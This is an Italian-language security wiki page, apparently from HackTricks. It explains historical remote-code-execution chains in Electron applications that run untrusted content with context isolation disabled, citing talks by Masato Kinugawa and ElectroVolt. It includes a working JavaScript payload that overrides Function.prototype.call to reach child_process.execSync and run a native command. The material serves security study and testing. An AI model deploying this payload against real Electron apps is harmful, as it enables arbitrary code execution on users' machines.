# <span class="translation-source-anchor" id="electron-context-isolation-rce-via-internal-code"></span>RCE in Electron tramite codice interno con isolamento del contesto disattivato

{{#include ../../banners/hacktricks-training.md}}

Questi sono **schemi di sfruttamento storici** per applicazioni Electron che eseguivano contenuti non attendibili nel renderer senza isolamento del contesto. L'isolamento del contesto è attivo per impostazione predefinita da Electron 12 ed è tuttora un'impostazione di sicurezza consigliata.<sup>[[1]](#references)</sup> I dettagli interni variano a seconda della versione di Electron e Node.js, quindi riproduci una catena di exploit usando le versioni incluse nell'applicazione bersaglio.

## <span class="translation-source-anchor" id="example-1-overriding-functionprototypecall"></span>Esempio 1: sovrascrittura di `Function.prototype.call`

Questo esempio è tratto dalla presentazione di Masato Kinugawa a CureCon.<sup>[[2]](#references)</sup>

Nella versione storica interessata di Electron, il codice interno di ASAR registrava un listener `exit` di process. Poiché il codice della pagina e il codice interno di Electron condividevano i prototipi JavaScript quando l'isolamento del contesto era disattivato, il codice del renderer poteva sostituire `Function.prototype.call` prima che venisse eseguito il listener interno.<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```javascript
process.on("exit", function () {
  for (let p in cachedArchives) {
    if (!hasProp.call(cachedArchives, p)) continue
    cachedArchives[p].destroy()
  }
})
```

![Percorso del codice interno di Electron asar.js usato nell'esempio di RCE con isolamento del contesto disattivato](<../../images/image (1070).png>)

Il listener veniva invocato dal meccanismo degli eventi di Node.js. La pagina originale rimandava a un percorso `bin/events.js` non più valido; il codice sorgente disponibile dello stesso commit storico si trova in `lib/events.js`.<sup>[[5]](#references)</sup>

![Percorso del codice events.js di Node raggiunto dalla catena RCE di Electron con isolamento del contesto disattivato](<../../images/image (793).png>)

In questo percorso, `self` è l'oggetto process di Node.js:

![RCE in Electron tramite codice interno di Electron con isolamento del contesto disattivato - Esempio 1: dove "self" è l'oggetto process di Node](<../../images/image (700).png>)

L'oggetto process storico esponeva un percorso per arrivare a `require`:

```
process.mainModule.require
```

Poiché il dispatcher dei listener invocava il gestore usando l'oggetto process, sovrascrivendo `call` era possibile recuperare quell'oggetto ed eseguire un comando nativo:

```html
<script>
  Function.prototype.call = function (process) {
    process.mainModule.require("child_process").execSync("calc")
  }
  location.reload() // Trigger the listener during navigation
</script>
```

## <span class="translation-source-anchor" id="example-2-prototype-pollution"></span>Esempio 2: inquinamento dei prototipi

La presentazione di ElectroVolt illustra un'altra catena storica che ottiene un oggetto `require` tramite inquinamento dei prototipi.<sup>[[4]](#references)</sup>

Leak:

<figure><img src="../../images/image (279).png" alt=""><figcaption></figcaption></figure>

Exploit:

<figure><img src="../../images/image (89).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Documentazione di Electron - Isolamento del contesto](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [2] [Electron: sfruttare l'assenza dell'isolamento del contesto - CureCon](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41)
- [3] [Codice sorgente storico di Electron - lib/common/asar.js](https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36)
- [4] [ElectroVolt: violare le app desktop più diffuse e scoprire una nuova superficie di attacco in Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [5] [Codice sorgente storico di Node.js - dispatch dei listener in `lib/events.js`](https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/lib/events.js#L156-L231)

{{#include ../../banners/hacktricks-training.md}}
